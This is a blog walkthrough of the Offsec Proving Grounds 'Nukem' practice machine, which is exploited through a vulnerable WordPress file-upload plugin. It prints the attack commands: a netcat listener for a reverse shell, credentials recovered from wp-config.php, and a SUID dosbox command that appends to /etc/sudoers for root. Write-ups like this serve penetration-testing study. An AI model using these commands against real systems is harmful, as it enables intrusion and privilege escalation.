---
layout: post
title: "Offsec Proving Grounds - Nukem Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-28
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, rce, suid, sudo, ssh]
img: ":2025-11-28-nukem/Pasted-image-20251128182326.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Nukem — Proving Grounds

**IP:** 192.168.152.105
**OS:** Linux (Arch-based)
**Stack:** Apache 2.4.46 / WordPress 5.5.1 / PHP 7.4.10 / MariaDB / nginx 1.18.0 / Werkzeug
**Vulnerability chain:** WPScan → `simple-file-list` 4.2.2 (EDB-48979) unauthenticated file upload RCE → `http` user → `wp-config.php` (`commander:CommanderKeenVorticons1990`) → SSH → SUID `dosbox` → mount `/` as drive C → append to `/etc/sudoers` → `sudo -s` → root

---

## 1. Overview

Nukem runs a WordPress site with an outdated `simple-file-list` plugin that allows unauthenticated PHP file upload. The exploit uploads a PHP webshell, renames it to `.php`, and triggers a reverse shell as the `http` web user. `wp-config.php` contains hardcoded database credentials that also work for SSH as the `commander` user. Post-foothold, `dosbox` has the SUID bit set. Rather than launching a VNC session to run the DOSBox GUI, dosbox can be driven entirely from the command line using `-c` flags: mounting the host filesystem as drive C and appending a sudoers entry for `commander`. Once sudoers is patched, `sudo -s` gives a root shell.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.152.105
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.3 |
| 80 | HTTP | Apache 2.4.46 — WordPress 5.5.1 |
| 3306 | MySQL | MariaDB (no external access) |
| 5000 | HTTP | Werkzeug 1.0.1 / Python 3.8.5 |
| 13000 | HTTP | nginx 1.18.0 |
| 36445 | NetBIOS | Samba 4 |

### 2.2 WordPress Enumeration

```bash
wpscan --url http://192.168.152.105/ --enumerate p
```

Identified plugin: `simple-file-list` version 4.2.2. Research confirmed EDB-48979 — unauthenticated arbitrary file upload with extension bypass leading to RCE.

---

## 3. Exploitation

### Step 1 — simple-file-list RCE (EDB-48979)

```bash
nc -nlvp 80
python3 48979.py http://192.168.152.105
```

The exploit uploaded a PHP file disguised as a PNG, then renamed it to `.php` using the plugin's rename API. A request to the renamed file triggered the reverse shell payload.

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.152.105]
[http@nukem simple-file-list]$
```

**Why it works:** `simple-file-list` 4.2.2 allowed unauthenticated file uploads and exposed an endpoint to rename uploaded files. Renaming a `.png` containing PHP code to `.php` bypassed the upload extension check and allowed the web server to execute the file.

### Step 2 — Credential recovery from wp-config.php

```bash
cat /var/www/html/wp-config.php
```

```php
define( 'DB_USER', 'commander' );
define( 'DB_PASSWORD', 'CommanderKeenVorticons1990' );
```

### Step 3 — SSH as commander

```bash
ssh commander@192.168.152.105  # CommanderKeenVorticons1990
# [commander@nukem ~]$
```

**Why it works:** Web applications frequently reuse OS user credentials in their database configuration. The `DB_USER` matched an OS account, and the password was identical.

---

## 4. Privilege Escalation

### Step 1 — Discover SUID dosbox

```bash
find / -perm -u=s -type f 2>/dev/null | grep dosbox
# /usr/bin/dosbox
```

`dosbox` had the SUID bit set. The standard path requires a graphical session to mount the filesystem interactively. The CLI approach is more reliable.

### Step 2 — Patch /etc/sudoers via dosbox command-line

dosbox accepts `-c` flags that execute internal DOS commands at startup. By mounting `/` as drive C inside dosbox (which runs as root via SUID), file writes go to the real filesystem with root permissions.

```bash
LFILE='/etc/sudoers'
/usr/bin/dosbox -c 'mount c /' \
  -c "echo commander ALL=(ALL:ALL) ALL >>c:$LFILE" \
  -c exit
```

Despite ALSA audio errors on stdout (no sound card), the mount and write completed successfully.

### Step 3 — Escalate to root

```bash
sudo -s
# [sudo] password for commander: CommanderKeenVorticons1990

[root@nukem ~]# cat /root/proof.txt
72dd63544137d2bdfc021f2aa6a5fa1e
```

**Why it works:** dosbox's SUID bit causes it to execute as root. The `-c 'mount c /'` command mounts the host's root filesystem inside the DOS emulator as drive C. Subsequent `-c "echo ... >>c:/etc/sudoers"` writes through that mount with root privileges, effectively appending to the real `/etc/sudoers`. The `exit` flag closes dosbox immediately. Once sudoers is patched, `sudo -s` with commander's known password gives a root shell.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
nukem
root
72dd63544137d2bdfc021f2aa6a5fa1e

inet 192.168.152.105/24
```

---

## 6. What I Learned

**What worked:**
- WPScan plugin enumeration immediately identified the vulnerable plugin version — the EDB number came from a one-line search
- Reading `wp-config.php` before doing anything else after getting the shell — database credentials as SSH credentials is one of the most reliable lateral movement paths in CTF environments
- Driving dosbox entirely from the CLI with `-c` flags — avoided the VNC dependency entirely, making the attack reproducible in any shell environment

**Key takeaway:**
Any SUID binary that can write to files (via mount, scripting, or I/O redirection) is a potential root write primitive. dosbox's `-c mount` + `-c echo` chain is the minimal exploitation path: one command, no GUI, no interactivity. The pattern generalises: SUID binary → write to `/etc/sudoers` or `/etc/passwd` → escalate. When a SUID binary has filesystem access, check if it can write privileged files before investing time in binary exploitation.

---

## 7. References

- EDB-48979 — WordPress simple-file-list 4.2.2 unauthenticated RCE
- dosbox SUID + `-c mount` filesystem access
- GTFOBins dosbox — filesystem write via SUID
